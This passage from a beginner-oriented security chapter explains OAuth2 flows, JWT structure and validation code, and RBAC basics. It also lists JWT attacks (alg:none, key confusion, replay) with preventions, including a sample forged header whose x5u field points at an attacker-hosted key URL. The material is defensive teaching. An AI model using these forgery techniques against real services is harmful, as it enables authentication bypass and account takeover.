**`==` and `=`** — `=` here means "is computed as" (assignment: store this value under this name). `==` asks whether two things are equal. So `IdP verifies: SHA256(code_verifier) == stored code_challenge` means the IdP computes the fingerprint of what you sent and compares it with the one it remembered.

**`#` comments** — In this pseudo-code, text after `#` is a note for humans, ignored by computers.

**Authorization step vs token exchange step** — Two moments in the flow: first the user logs in and the app sends the challenge; later the app trades the code for tokens and sends the verifier.

</details>

```
Use case: User-facing applications where a human logs in.
Client type: Web apps, mobile apps, SPAs (Single-Page Applications)

Key properties:
  - User interacts directly with the Identity Provider (IdP)
  - Client never sees the user's credentials (password stays at IdP)
  - PKCE required for all public clients (no client secret possible in browser/mobile)
  - Returns: access_token (short-lived, 1h), refresh_token (long-lived, 30 days)
  
PKCE algorithm:
  code_verifier = random_base64_url(32)  # 256 bits of entropy
  code_challenge = BASE64URL(SHA256(code_verifier))
  
  At authorization: send code_challenge
  At token exchange: send code_verifier
  IdP verifies: SHA256(code_verifier) == stored code_challenge
```

#### Client Credentials (Service-to-Service)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Service-to-service / machine-to-machine (M2M)** — One program calling another program, with no human at a keyboard. Examples: the orders service asking the products service for prices.

**Backend service** — A program running on servers that users never see directly but that does the real work (storing orders, calculating prices).

**Cron job** — A task that the computer runs automatically on a timetable, like "every night at 2 am, tidy the data". The name comes from the Unix scheduling tool called cron.

**Batch processor** — A program that handles a large pile of work in one go (for instance, processing all of today's payments) rather than one request at a time.

**`POST /oauth/token`** — An HTTP request using the `POST` verb (send data to be processed) to the address `/oauth/token` on the auth server, the standard place to ask for tokens.

**`Content-Type` header** — A header telling the receiver what format the body is in. `application/x-www-form-urlencoded` is the classic web-form format: `name=value` pairs joined by `&`, with special characters percent-encoded (a space becomes `%20`).

**`grant_type=client_credentials`** — A parameter telling the auth server which recipe you are using.

**`client_id` and `client_secret`** — The program's public name and its secret password. Together they are the program's identity papers.

**`scope`** — A list of specific things the token may be used for, separated by spaces. `read:products write:inventory` means "read products" and "write inventory". It is the *least privilege* idea: ask for only what you need. (Least privilege is giving the minimum access needed to do a job and nothing more.)

**JSON (JavaScript Object Notation)** — A plain-text way of writing structured data: `{ "name": "value" }` with curly braces for a collection of labelled items, double-quoted labels, and commas between items. Almost all web APIs use it.

**Response** — What the server sends back. Here a JSON object with four fields.

**`access_token`** — The token itself, a long string. `"eyJhbG..."` is a shortened example; the `...` means "continues".

**`token_type: "Bearer"`** — Means "bearer token": whoever *bears* (holds) it is treated as authorised, like cash. No further proof of ownership is asked. So it must be protected well.

**`expires_in: 3600`** — How many seconds until the token stops working. 3600 seconds = 1 hour.

**No user context** — The token says "this is the orders service", not "this is Alice". Permissions apply to the program.

**Secrets manager vs environment variable** — A *secrets manager* is a product for storing secrets safely with access controls and logs; an *environment variable* is a named setting passed to the program when it starts, easy to leak. *(explained fully in "Why This Matters" above)*

**Cached and reused** — Kept in memory so you do not ask the auth server again until the token expires. Asking for a new token on every API call would waste time and overload the auth server.

**Rotate in Vault** — Replace the secret with a new one using HashiCorp Vault; services then fetch the new value themselves. *(Vault explained fully in "6. Secrets Management with HashiCorp Vault")*

</details>

```
Use case: Machine-to-machine authentication (no user involved).
Client type: Backend services, cron jobs, batch processors

POST /oauth/token
  Content-Type: application/x-www-form-urlencoded
  
  grant_type=client_credentials
  &client_id=service-a-id
  &client_secret=service-a-secret
  &scope=read:products write:inventory

Response:
  {
    "access_token": "eyJhbG...",
    "token_type": "Bearer",
    "expires_in": 3600,
    "scope": "read:products write:inventory"
  }

Key properties:
  - No user context: token represents the SERVICE, not a user
  - client_secret must be stored in secrets manager, not env vars
  - Token cached and reused until expiry (don't re-request per API call)
  - Rotate client_secret in Vault; services auto-fetch new secret on rotation
```

#### Device Authorization Flow (IoT / CLI Tools)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Device with limited input** — A gadget where typing a password is painful or impossible: a smart TV with a remote, or a program with no web browser.

**IoT (Internet of Things)** — Everyday objects connected to the Internet: smart speakers, thermostats, cameras, sensors.

**CLI (Command-Line Interface) tool** — A program you control by typing text commands into a terminal window instead of clicking buttons. Examples: the GitHub CLI (`gh`), the AWS CLI. Developers use them constantly.

**Device code / user code** — Two codes made by the auth server. The *device code* is a long secret the device keeps for itself. The *user code* (`WDJB-MJHT`) is short and easy to type on a phone.
- *Analogy:* a TV shows "go to this website and enter code X". Your phone does the hard typing; the TV waits.

**`verification_uri`** — The web address the user visits on their phone or laptop to enter the code and log in.

**`expires_in: 1800`** — The codes stop working after 1800 seconds (30 minutes).

**`interval: 5` / poll** — To *poll* means to ask again and again at regular intervals: "has the user approved yet?" every 5 seconds. Polling is simple but wasteful; asking too often is rude, so the server tells the device the minimum spacing.
- *Analogy:* a child in the back seat asking "are we there yet?" every five seconds.

**Arrow `←` annotations** — In the snippet, `← text` is a human note pointing at the line above it. It is not part of the data.

**`→`** — Means "then" or "which gives": `Device → POST /device/code` reads "the device sends a POST request to /device/code".

**Approve** — The user logging in and clicking "allow" on their phone. Only then does the auth server hand the device its token.

**GitHub CLI, AWS CLI, Google TV, kubectl** — Examples of programs that use this flow. *GitHub* is a website for hosting code; *AWS (Amazon Web Services)* is Amazon's cloud-computing business; *Google TV* is a smart-TV platform; *kubectl* is the command-line tool for controlling Kubernetes (a system that runs and manages many programs across many servers, see Chapter 16). *OIDC* is OpenID Connect, the login layer on OAuth2.

</details>

```
Use case: Devices with limited input (TV, CLI tool, IoT sensor)

Device → POST /device/code
Response: {
  "device_code": "GmRhmh...",
  "user_code": "WDJB-MJHT",        ← User enters this code on their phone
  "verification_uri": "https://example.com/device",
  "expires_in": 1800,
  "interval": 5                    ← Poll every 5 seconds
}

User: visits verification_uri on phone, enters "WDJB-MJHT", logs in

Device: polls POST /token with device_code every 5 seconds
  → Gets access_token when user approves

Use cases: GitHub CLI, AWS CLI, Google TV, Kubernetes kubectl with OIDC
```

#### Token Refresh (Maintaining Sessions)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Session** — The ongoing period during which you are "logged in". Behind the scenes it is kept alive by tokens.

**Short-lived vs long-lived** — Short-lived tokens (minutes) limit damage if stolen; long-lived ones (days) are convenient but riskier. Using both gives safety and convenience: the short one does the work, the long one only renews it.

**Silently refreshes** — The app swaps the old token for a new one in the background, so the user never sees a login screen.

**Python** — A very popular, beginner-friendly programming language. The code is written in Python. Indentation (spaces at the start of a line) shows which lines belong together.

**Comments (`#` and `"""docstring"""`)** — Notes for humans. Text after `#` is ignored. Text in triple quotes right after a function line is its *docstring*, a short description of what the function does.

**`import`** — Brings in code written by someone else. `import time` loads Python's built-in clock tools. `import httpx` loads a library (a bundle of ready-made code) for making HTTP requests.

**Library** — A collection of pre-written code you reuse so you don't write everything yourself. `httpx` is a Python library for sending HTTP requests.

**`class` and `__init__`** — A *class* is a blueprint for creating objects that bundle together data and the actions that use it. `class TokenManager:` defines a blueprint. `__init__` is the special set-up action that runs when an object is created; it stores the starting values.
- *Analogy:* a class is a cookie cutter; each object is one cookie.

**`self`** — Inside a class, a name referring to "this particular object". `self.client_id = client_id` means "store the given client id inside this object".

**`def` / function / method** — `def` defines a function, a named, reusable list of steps. A function inside a class is a *method*. Names starting with `_` (like `_refresh`) are, by convention, "internal; not for outside use".

**Type hints (`: str`, `-> str`, `: dict`)** — Optional labels saying what kind of value goes in or comes out. `str` is text, `dict` is a dictionary (a set of labelled values), and `-> str` means "returns text". They help humans and tools and do not change how the program runs.

**`None`** — Python's way of saying "nothing / no value yet". `self._access_token = None` means "we have no token yet".

**`0`, `time.time()`** — `time.time()` returns the current clock time as a number of seconds since 1 January 1970 (called "Unix time" or the epoch). `self._expires_at = 0` means "expired long ago".

**`if`, `and`, `<`, `return`** — `if` runs the next lines only when a condition is true. `and` requires both conditions. `<` means "less than". `return` hands a result back to whoever called the function.

**`- 30` (30-second buffer)** — The check `time.time() < self._expires_at - 30` means "the token is still good for at least 30 more seconds". The buffer avoids using a token that expires mid-request.

**`async def`, `await`, `async with`** — Tools for programs that wait for slow things (like network replies) without freezing. `async def` marks a function that may pause. `await` means "pause here until this slow thing finishes, and let other work proceed meanwhile". `async with` opens a resource (here an HTTP client) and guarantees it is closed afterwards.
- *Analogy:* a waiter who takes your order, then serves other tables while the kitchen cooks, instead of standing at the kitchen door.

**`httpx.AsyncClient()` and `client.post(url, data={...})`** — Create an HTTP client and send a POST request to the address in `url` with the given form fields (`data=`). The braces `{...}` hold labelled values.

**`response.status_code == 400`** — Every HTTP response has a number. 200 = success. 400 = "bad request" (here, the refresh token was rejected, which happens when it is expired or revoked). 401 = "not authenticated", 403 = "authenticated but not allowed".

**`raise_for_status()`** — Stops with an error if the response number signals failure (4xx or 5xx). `5xx` numbers mean the server broke.

**`response.json()` and `data.get("refresh_token")`** — `.json()` turns the response text into a Python dictionary. `.get(key)` fetches a value but gives `None` if it is missing rather than crashing; `data["expires_in"]` (square brackets) crashes if missing.

**`grant_type: "refresh_token"`** — Tells the auth server "I am using a refresh token to ask for a new access token".

**`_store_tokens`** — A small helper that saves the new tokens and works out the new expiry time: now plus `expires_in` seconds.

*Note:* the `_authenticate` method here uses the Client Credentials recipe. By the standard, that recipe usually does *not* return a refresh token (the program can simply ask for a fresh token with its secret). The refresh branch matters for flows with a human, such as Authorization Code. Treat this class as a teaching illustration of the pattern: use the token until nearly expired, then renew it.

</details>

```python
# Access token typically short-lived (15 min - 1 hour)
# Refresh token long-lived (days to weeks)
# Application silently refreshes to maintain session

import time
import httpx

class TokenManager:
    def __init__(self, client_id: str, client_secret: str, token_url: str):
        self.client_id = client_id
        self.client_secret = client_secret
        self.token_url = token_url
        self._access_token = None
        self._refresh_token = None
        self._expires_at = 0
    
    async def get_token(self) -> str:
        """Returns a valid access token, refreshing if necessary."""
        # Check if current token is still valid (with 30s buffer)
        if self._access_token and time.time() < self._expires_at - 30:
            return self._access_token
        
        # Token expired or about to expire: refresh
        if self._refresh_token:
            return await self._refresh()
        
        # No token at all: full authentication
        return await self._authenticate()
    
    async def _refresh(self) -> str:
        async with httpx.AsyncClient() as client:
            response = await client.post(self.token_url, data={
                "grant_type": "refresh_token",
                "refresh_token": self._refresh_token,
                "client_id": self.client_id,
                "client_secret": self.client_secret,
            })
        
        if response.status_code == 400:
            # Refresh token expired or revoked: full re-auth
            self._refresh_token = None
            return await self._authenticate()
        
        response.raise_for_status()
        data = response.json()
        self._store_tokens(data)
        return self._access_token
    
    async def _authenticate(self) -> str:
        async with httpx.AsyncClient() as client:
            response = await client.post(self.token_url, data={
                "grant_type": "client_credentials",
                "client_id": self.client_id,
                "client_secret": self.client_secret,
                "scope": "read:products",
            })
        response.raise_for_status()
        data = response.json()
        self._store_tokens(data)
        return self._access_token
    
    def _store_tokens(self, data: dict):
        self._access_token = data["access_token"]
        self._refresh_token = data.get("refresh_token")
        self._expires_at = time.time() + data["expires_in"]
```

---

### 2. JWT: Structure, Validation, and Vulnerabilities

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**JWT (JSON Web Token, pronounced "jot")** — A compact piece of text that carries a few facts about a user or program (who they are, what they may do, until when) together with a digital signature proving the facts were issued by a trusted party and not changed. Anyone holding the right key can check the signature without asking the issuer.
- *Analogy:* a concert ticket with a hologram. The ticket lists your seat; the hologram proves it is genuine.

**JSON** — A plain-text format for structured data: `{"name": "Alice", "age": 30}`. Curly braces hold labelled items, square brackets hold lists. *(also explained in "Client Credentials (Service-to-Service)")*

**Claim** — One labelled fact inside a JWT, such as `"sub": "user-123"`. The collection of all facts in the payload is called the *claims*.

**Base64URL encoding** — A way of writing any data using only letters, digits, `-` and `_` so it travels safely inside web addresses and headers. It is **not encryption**: anyone can decode it. This means that anything in a JWT payload can be read by anyone who holds the token. A JWT guarantees *integrity* (it was not altered), not *secrecy*, so never put passwords inside.

**Three parts separated by dots** — A JWT is `header.payload.signature`. Each part is Base64URL text. The long strings starting `eyJ` are simply Base64URL of text starting with `{"`, which is why every JWT starts with those letters.

**Header** — The first part: metadata about the token itself, such as which signing recipe was used.
- `alg` — the signing **algorithm** (a precise recipe). `RS256` means "RSA signature with the SHA-256 fingerprint function".
- `typ` — type of the token, `JWT`.
- `kid` — **Key ID**, a label saying which of the issuer's keys was used. Issuers have several keys over time, so the receiver needs to know which one to use.

**Payload** — The second part: the claims.
- `sub` (subject) — who the token is about, a unique id such as `user-123`.
- `email`, `roles` — ordinary data about the user. `roles: ["user"]` is a list with one role.
- `aud` (audience) — which service the token is intended for.
- `iss` (issuer) — who created the token.
- `iat` (issued at) and `exp` (expiration) — the creation time and the stop-working time, written as **Unix timestamps**: the number of seconds since 1 January 1970. `exp` minus `iat` here is 3600 seconds, one hour.

**Signature** — The third part: the digital signature over the first two parts. If anyone changes a single character of header or payload, the signature no longer matches and verification fails.

**Public-key (asymmetric) cryptography** — A scheme using a *pair* of related keys: a **private key** that is kept secret and used to *sign*, and a **public key** that anyone may have and that can only *verify*. You cannot work out the private key from the public one.
- *Analogy:* a wax seal: only the owner has the ring (private key); everybody can recognise the seal pattern (public key).

**RSA** — A famous public-key algorithm based on the difficulty of factoring huge numbers. `2048-bit` refers to its key size.

**SHA256** — A hash function that turns data into a fixed 256-bit fingerprint, irreversible and extremely sensitive to change. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**`RSA_SIGN(SHA256(...), private_key)` and `RSA_VERIFY(...)`** — Pseudo-code. Reading inside out: take header, a dot, and payload, glue them as text (`+` means "join text together"); fingerprint it with SHA256; sign the fingerprint with the private key. Verification takes the signature and the public key and answers yes or no.

**Public key identified by `kid`** — The receiver looks up the public key whose label matches the header's `kid`.

**`.SIGNATURE`** — A placeholder in the sample standing in for the real signature text.

**Issuer / identity provider** — The service that creates and signs tokens. *(explained fully in "Learning Objectives" above)*

</details>

A JSON Web Token (JWT) consists of three Base64URL-encoded parts separated by dots:

```
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImtleS0xIn0
.eyJzdWIiOiJ1c2VyLTEyMyIsImVtYWlsIjoidXNlckBleGFtcGxlLmNvbSIsInJvbGVzIjpbInVzZXIiXSwiYXVkIjoiYXBpLmV4YW1wbGUuY29tIiwiaXNzIjoiaHR0cHM6Ly9hdXRoLmV4YW1wbGUuY29tIiwiaWF0IjoxNzA1MzEyMDAwLCJleHAiOjE3MDUzMTU2MDB9
.SIGNATURE

Part 1 — Header (decoded):
{
  "alg": "RS256",          ← Signing algorithm (RSA + SHA256)
  "typ": "JWT",
  "kid": "key-1"           ← Key ID: which public key to verify with
}

Part 2 — Payload (decoded):
{
  "sub": "user-123",       ← Subject: unique user identifier
  "email": "user@example.com",
  "roles": ["user"],
  "aud": "api.example.com",  ← Audience: which service this token is for
  "iss": "https://auth.example.com",  ← Issuer: who created this token
  "iat": 1705312000,       ← Issued At: Unix timestamp
  "exp": 1705315600        ← Expiration: 1 hour after iat
}

Part 3 — Signature:
  RS256: RSA_SIGN(SHA256(base64url(header) + "." + base64url(payload)), private_key)
  Verification: RSA_VERIFY(signature, public_key_identified_by_kid)
```

#### The Five Critical JWT Validation Steps

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Validation** — Checking that a token is acceptable before trusting it. A token must never be trusted merely because it "looks right": anybody can write text that looks like a JWT. *(explained fully in "Learning Objectives" above)*

**The five checks**
1. **Algorithm restriction** — only accept signing recipes you chose in advance.
2. **Signature verification** — the signature must match the content under the issuer's public key. Stops forgery.
3. **Expiration** — the current time must be earlier than `exp`. Limits how long a stolen token is useful.
4. **Audience** — `aud` must name *your* service. Stops a token meant for service A from working on service B.
5. **Issuer** — `iss` must be the identity provider you trust. Stops tokens issued by some other provider.

**Attack classes the comments name** — *Forgery* means creating a fake token. *Replay* means re-sending a captured genuine token later. *Confused deputy* is when a program with legitimate authority is tricked into using it for the wrong party (here: a service accepts a token that was issued for a different service). *Cross-IdP token use* means a token from an untrusted provider is accepted as if from the trusted one.

**Python imports** — `from jose import jwt, JWTError` loads the JWT tools of the `python-jose` library; `ExpiredSignatureError` is a specific error for expired tokens; `httpx` makes HTTP requests; `time` reads the clock. A *library* is ready-made code from others.

**`class JWTValidator` / `__init__` / `self`** — A blueprint bundling validator settings (`jwks_uri`, `audience`, `issuer`) and actions (`validate`). `__init__` stores starting values; `self` means "this object". *(class/self explained fully in "Token Refresh (Maintaining Sessions)" above)*

**JWKS (JSON Web Key Set) and `jwks_uri`** — A public web page listing an issuer's *current public keys* in JSON, each with a `kid`. The `jwks_uri` is its address. Receivers download this list to verify signatures; no secrets are involved because these are public keys.

**Cache (`_jwks_cache`)** — A saved copy kept close at hand so you do not have to re-download it for every request. `{}` is an empty dictionary (labelled storage). `_jwks_fetched_at` remembers when it was last downloaded.

**`async def`, `await`, `async with`** — Python's way to wait for slow network operations without freezing the program. *(explained fully in "Token Refresh (Maintaining Sessions)" above)*

**`-> dict`, `: str`** — Type hints; labels saying what goes in and out. `dict` is a labelled collection of values.

**Docstring and `#` comments** — Notes for humans, ignored by the computer.

**`try` / `except` / `raise`** — Error handling. Code in `try` is attempted; if it fails with the named error, the `except` block runs instead of crashing. `raise AuthError(...)` deliberately triggers an error with a message. `f"...{e}"` is an *f-string*: text with live values inserted where `{...}` appears.

**`jwt.get_unverified_header(token)`** — Reads the header without checking the signature. That is risky by nature: the header is written by whoever made the token (possibly an attacker), so you may read `kid` from it, but you must never let it dictate security decisions such as the algorithm.

**`ALLOWED_ALGORITHMS = {"RS256", "ES256"}`** — A *set* (unordered collection with no duplicates) of the only recipes you accept. `ES256` is signing with ECDSA (elliptic-curve cryptography) on the P-256 curve and SHA-256: smaller keys and signatures than RSA at similar strength. `header.get("alg") not in ALLOWED_ALGORITHMS` means "reject if the claimed recipe is not on our list".

**Allowlist (whitelist)** — A list of what is permitted, with everything else refused. Safer than a blocklist (refuse only known bad things) because new bad things are not on the blocklist.

**`alg: none`** — A legal but dangerous value meaning "unsigned". Must never be allowed. *(explained fully in "JWT Attack Vulnerabilities" below)*

**`public_key = await self._get_public_key(kid)`** — Fetch the correct verification key by `kid`.

**`jwt.decode(token, public_key, algorithms=..., options=..., audience=..., issuer=...)`** — One library call that checks the signature, expiry, audience and issuer together and returns the claims. `algorithms=list(ALLOWED_ALGORITHMS)` passes the allowlist explicitly. `options={"verify_exp": True}` insists on the expiry check.

**`except ExpiredSignatureError` / `except JWTError`** — Handle expired tokens separately from other validation failures.

**`300` seconds cooldown / DoS** — The key list is re-downloaded at most once every 5 minutes. *DoS (Denial of Service)* means overwhelming a service until it stops responding. Without a cooldown an attacker could send tokens with random `kid`s, each forcing a download, and flood both you and the issuer.

**`timeout=5.0`** — Give up on the download after 5 seconds rather than hanging forever.

**`{key["kid"]: key for key in jwks["keys"]}`** — A *dictionary comprehension*: build a labelled collection mapping each key's `kid` to the key.

**Key rotation** — The issuer periodically starts using a new key. Receivers notice an unknown `kid`, refresh the list and find the new key.

**`class AuthError(Exception): pass`** — Defines your own error type with no extra behaviour. `pass` means "nothing here".

*Note:* `python-jose`, used in these samples, has had security advisories and is only lightly maintained. Many teams now prefer libraries like PyJWT or Authlib. Also, expiry limits how long a stolen token is useful; it does not by itself prevent replay within the validity window.

</details>

```python
from jose import jwt, JWTError
from jose.exceptions import ExpiredSignatureError
import httpx
import time

class JWTValidator:
    def __init__(self, jwks_uri: str, audience: str, issuer: str):
        self.jwks_uri = jwks_uri
        self.audience = audience
        self.issuer = issuer
        self._jwks_cache = {}
        self._jwks_fetched_at = 0
    
    async def validate(self, token: str) -> dict:
        """
        Validate JWT and return claims. Raises on any validation failure.
        
        The five critical validation steps:
        1. Algorithm restriction (prevent alg confusion)
        2. Signature verification (prevent forgery)
        3. Expiration check (prevent token replay)
        4. Audience validation (prevent token confused deputy)
        5. Issuer validation (prevent cross-IdP token use)
        """
        
        # Step 0: Decode header WITHOUT verification to get kid and alg
        # WARNING: unverified_header() does NOT verify — never trust its claims
        try:
            header = jwt.get_unverified_header(token)
        except JWTError as e:
            raise AuthError(f"Malformed token header: {e}")
        
        # Step 1: ALGORITHM RESTRICTION
        # NEVER accept: "alg": "none" (no signature = anyone can forge)
        # NEVER accept: any algorithm not in your explicit allowlist
        # NEVER let the token choose the algorithm
        ALLOWED_ALGORITHMS = {"RS256", "ES256"}
        if header.get("alg") not in ALLOWED_ALGORITHMS:
            raise AuthError(
                f"Forbidden algorithm: {header.get('alg')}. "
                f"Only {ALLOWED_ALGORITHMS} are permitted."
            )
        
        # Step 2: FETCH PUBLIC KEY for signature verification
        kid = header.get("kid")
        public_key = await self._get_public_key(kid)
        
        try:
            # Step 2 (cont): SIGNATURE VERIFICATION
            # jose library verifies signature as part of decode()
            # We pass algorithms= explicitly — never let the library infer from token
            claims = jwt.decode(
                token,
                public_key,
                algorithms=list(ALLOWED_ALGORITHMS),  # Explicit allowlist
                
                # Step 3: EXPIRATION — jose checks exp claim automatically
                options={"verify_exp": True},
                
                # Step 4: AUDIENCE — reject if aud != our service identifier
                audience=self.audience,
                
                # Step 5: ISSUER — reject if iss != our trusted identity provider
                issuer=self.issuer,
            )
        except ExpiredSignatureError:
            raise AuthError("Token has expired")
        except JWTError as e:
            raise AuthError(f"Token validation failed: {e}")
        
        return claims
    
    async def _get_public_key(self, kid: str) -> dict:
        """Fetch JWKS and cache. Refresh if kid not found (key rotation)."""
        
        # Try cache first
        if kid in self._jwks_cache:
            return self._jwks_cache[kid]
        
        # Refresh JWKS (max once per 5 minutes to prevent DoS via unknown kids)
        now = time.time()
        if now - self._jwks_fetched_at < 300:  # 5-minute refresh cooldown
            raise AuthError(f"Unknown key ID: {kid}")
        
        async with httpx.AsyncClient() as client:
            response = await client.get(self.jwks_uri, timeout=5.0)
            response.raise_for_status()
            jwks = response.json()
        
        self._jwks_cache = {key["kid"]: key for key in jwks["keys"]}
        self._jwks_fetched_at = now
        
        if kid not in self._jwks_cache:
            raise AuthError(f"Key ID {kid} not found in JWKS")
        
        return self._jwks_cache[kid]


class AuthError(Exception):
    pass
```

#### JWT Attack Vulnerabilities

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Attack / attacker** — An attempt to make a system do something its owners did not intend, and the person doing it. Understanding attacks is how you learn why each defence exists.

**Crafted token / forged token** — A token written by hand by an attacker to look genuine.

**Algorithm confusion (`alg:none`)** — Attack 1. The attacker writes a header saying `"alg": "none"` ("this token has no signature") and any payload they like, e.g. "I am an admin". If the library honours the header and the server's code allows `none`, the token passes with no signature. *Prevention:* never list `none`; pass an explicit algorithm list to `decode()` so that the token cannot choose.

**Symmetric vs asymmetric signing** — *Asymmetric* (RS256): private key signs, public key verifies. *Symmetric* (HS256): one shared secret both signs and verifies, so everyone who verifies could also forge. **HMAC** (Hash-based Message Authentication Code) is the symmetric recipe: mix a secret with the data and hash it. `HS256` = HMAC with SHA-256.

**RS256 to HS256 confusion** — Attack 2. The attacker takes your *public* key (it is public by design, listed in the JWKS), writes a token claiming `HS256`, and signs it using that public key *as if it were an HMAC secret*. A naive library, told "use HS256", verifies with the same public key it already has, and the check passes. The attacker has forged a valid token without knowing any secret. *Prevention:* allow only RS256 or ES256 for such issuers and never mix the two families.

**JWKS endpoint** — The public address listing public keys. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**Missing audience validation / confused deputy** — Attack 3. A token meant for service A is presented to service B. If B skips the `aud` check, it accepts it. The "deputy" (B) is confused about who the token was meant for. *Prevention:* always check `aud`.

**Expired token replay** — Attack 4. A *replay* is re-sending a previously captured valid message. After logout the token may still verify if it has not yet expired. *Prevention:* short lifetimes (15 to 60 minutes), always check `exp`, and for sensitive actions keep a *revocation list*: a record of cancelled tokens.

**JTI (JWT ID)** — A unique identifier claim for each token, handy for listing individual tokens to revoke.

**Redis and SET** — *Redis* is a very fast database that keeps its data in the computer's main memory (RAM, the quick short-term working space of a computer) instead of on a slow disk, so lookups take about a millisecond or less. It is commonly used as a *cache* (a quick-access copy of data that is slow to fetch elsewhere). A Redis *SET* is a collection of unique items. Storing revoked token ids in one makes "is this token cancelled?" a very quick lookup.

**Header injection (x5u, jku, x5c)** — Attack 5. JWT headers can contain fields pointing to where the verification key can be found: `x5u` (a URL to an X.509 certificate), `jku` (URL to a key set), `x5c` (the certificate embedded in the token). If a library fetches keys from a URL *the token itself supplies*, the attacker points it at their own server and signs with their own key. *Prevention:* only ever fetch keys from a fixed, trusted address you configured.

**`PEM` / `evil.pem`** — PEM is a text file format for keys and certificates. `evil.pem` is the attacker's own file.

**Sanitization** — Cleaning or checking input before use so that malicious content cannot cause harm.

**Class of vulnerability** — A family of bugs sharing one cause: here, "trusting what the token says about how to verify it".

</details>

```
Attack 1: Algorithm Confusion (alg:none)
  Attacker crafts: {"alg": "none"} header + arbitrary payload + no signature
  Vulnerable library: accepts token with no signature if alg=none is allowed
  
  Prevention:
    NEVER include "none" in allowed algorithms list.
    Specify algorithms explicitly in decode() call — never let the token choose.

Attack 2: RS256 → HS256 Confusion
  Background: RS256 uses RSA keypair (private for signing, PUBLIC for verification)
               HS256 uses a SINGLE shared secret for both signing and verification
  
  Attack:
    Attacker obtains your public key (it's public! Available from JWKS endpoint)
    Attacker creates token with {"alg": "HS256"} header
    Attacker signs token with your PUBLIC KEY as the HMAC secret
    Vulnerable library: verifies HS256 signature using... the public key (treats it as HMAC secret)
    Verification PASSES because attacker used the same key as verifier
    
  Prevention:
    Explicitly restrict to {"RS256"} or {"ES256"} — never accept HS256 for public-key issuers.
    Never mix symmetric (HS256) and asymmetric (RS256) verification in the same codebase.

Attack 3: Missing Audience Validation
  Token issued for service-A (aud: "service-a.example.com") is presented to service-B.
  Service-B doesn't validate "aud" claim → accepts token not intended for it.
  Confused Deputy Attack: attacker uses a legitimate token for the wrong service.
  
  Prevention: ALWAYS validate aud claim. Reject tokens not addressed to your service.

Attack 4: Expired Token Replay
  User's token expires. User logs out. Attacker intercepts old token from network traffic.
  Attacker replays expired token to API 30 minutes later.
  
  Prevention:
    Short expiry (15-60 minutes for access tokens).
    Always verify exp claim.
    For sensitive operations: check token revocation list (Redis SET of revoked JTIs).

Attack 5: JWT Injection via Header Fields
  Some libraries trust custom header fields without sanitization:
  {"alg": "RS256", "x5u": "https://attacker.com/evil.pem"}
  x5u is a URL specifying where to fetch the public key from.
  Vulnerable library: fetches attacker's key → validates attacker's signature.
  
  Prevention: Never follow x5u, jku, or x5c header fields for key fetching.
  Only fetch keys from a hardcoded, trusted JWKS URI.
```

---

### 3. Role-Based Access Control (RBAC) at Scale

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Authorization model** — A systematic way of deciding who may do what. Different models suit different needs. RBAC is the most common one.

**User / resource / action** — A *user* is a person or program using the system. A *resource* is a thing that can be accessed (a product, an order, a file). An *action* is something done to it (read, create, update, delete).

**Permission** — One allowed combination of action and resource type, e.g. "create products". Written compactly as `products:create`.

**Role** — A named bundle of permissions, such as `admin`, `editor`, `viewer`. You give a person a role instead of assigning dozens of individual permissions.
- *Analogy:* job titles in a company. Anyone holding the title "cashier" gets the till key.

**RBAC (Role-Based Access Control)** — The model where: users are assigned roles; roles contain permissions; so a user's permissions are the sum of their roles' permissions. It is easy to understand and audit (check later who has what).

**Scale ("at scale")** — With thousands of users and roles and many requests per second, a design must stay fast and manageable. The chapter earlier mentioned avoiding O(n²) work, where cost grows with the *square* of the number of items (double the roles, four times the work).

**Thousands of roles** — Real companies accumulate many roles over time ("role explosion"); a design must not slow down because of it.

</details>

RBAC is the most widely used authorization model. Users are assigned roles; roles have permissions; permissions define what actions are allowed on what resources.

#### RBAC Data Model

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Database** — Organised, long-term storage of information on a computer, managed by special software so that many programs can read and change it safely. *PostgreSQL* (often "Postgres") is a very popular free one.

**Table, row, column** — A relational database stores data in *tables* like spreadsheets. Each *row* is one record (one role); each *column* is one attribute (name, description).
- *Example:* a `roles` table might have the rows (admin), (editor), (viewer).

**SQL (Structured Query Language)** — The standard language for creating tables and asking databases questions. A *query* is one such question. Keywords are customarily written in capitals. In SQL, `-- text` is a comment, a note for humans.

**`CREATE TABLE`** — Makes a new table. Inside parentheses you list columns, each with a name, a type and rules.

**UUID (Universally Unique Identifier)** — A 128-bit random-looking identifier like `3f2b8c1e-...` that is practically guaranteed to be unique across the whole world, so different systems can create ids without coordinating. `gen_random_uuid()` is a Postgres function that makes one.

**`PRIMARY KEY`** — The column (or set of columns) that uniquely identifies each row. No two rows may share it. A *composite* primary key uses several columns together: the *combination* must be unique.

**`DEFAULT`** — The value used if none is given when a row is created.

**`TEXT`** — A column type for text of any length.

**`UNIQUE` and `NOT NULL`** — Rules: `UNIQUE` forbids duplicates; `NOT NULL` forbids leaving the column empty (NULL means "no value / unknown").

**`REFERENCES roles(id)` (foreign key)** — States that the value must match an existing `id` in another table, so you cannot give someone a role that does not exist. It links tables.

**`ON DELETE CASCADE`** — If the referenced row is deleted, delete the rows that point to it automatically.

